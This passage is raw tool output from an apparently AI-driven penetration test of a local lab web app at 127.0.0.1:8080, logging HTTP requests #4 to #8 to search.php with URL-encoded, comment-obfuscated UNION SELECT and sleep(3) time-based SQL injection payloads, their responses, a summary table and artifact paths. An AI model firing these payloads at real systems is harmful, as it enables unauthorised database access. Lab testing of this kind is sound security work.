Status: 200
Size: 372 bytes
Duration: 8ms
request #4 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 116

username=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2C9%2C10%2Csleep%283%29%23
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3524798603.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:41:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #5 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 8ms
request #5 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 75

username=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2Fsleep%283%29%23
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-239082996.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:41:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #6 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 8ms
request #6 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 54

username=x%27%2F%2A%2A%2For%2F%2A%2A%2Fsleep%283%29%23
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3891036226.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:41:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #7 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 7ms
request #7 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 141

username=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2C9%2C10%2C11%2C12%2C13%2C14%2C15%2Csleep%283%29%23
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-941549147.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:41:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #8 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 20ms
request #8 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

username=x
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1750761490.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:41:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /search.php | 200 | 372 | 5ms | 
2 | /search.php | 200 | 372 | 5ms | 
3 | /search.php | 200 | 372 | 6ms | 
4 | /search.php | 200 | 372 | 8ms | 
5 | /search.php | 200 | 372 | 8ms | 
6 | /search.php | 200 | 372 | 8ms | 
7 | /search.php | 200 | 372 | 7ms | 
8 | /search.php | 200 | 372 | 20ms | 

[info] multi-packet summary: requests=8, sent=8, responses=8, filtered=0, errors=0, status=map[200:8]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/37_do_http_request_sleep_cols_matrix/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/37_do_http_request_sleep_cols_matrix/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/37_do_http_request_sleep_cols_matrix/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/37_do_http_request_sleep_cols_matrix/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/37_do_http_request_sleep_cols_matrix/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/37_do_http_request_sleep_cols_matrix/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/37_do_http_request_sleep_cols_matrix/manifest.json)
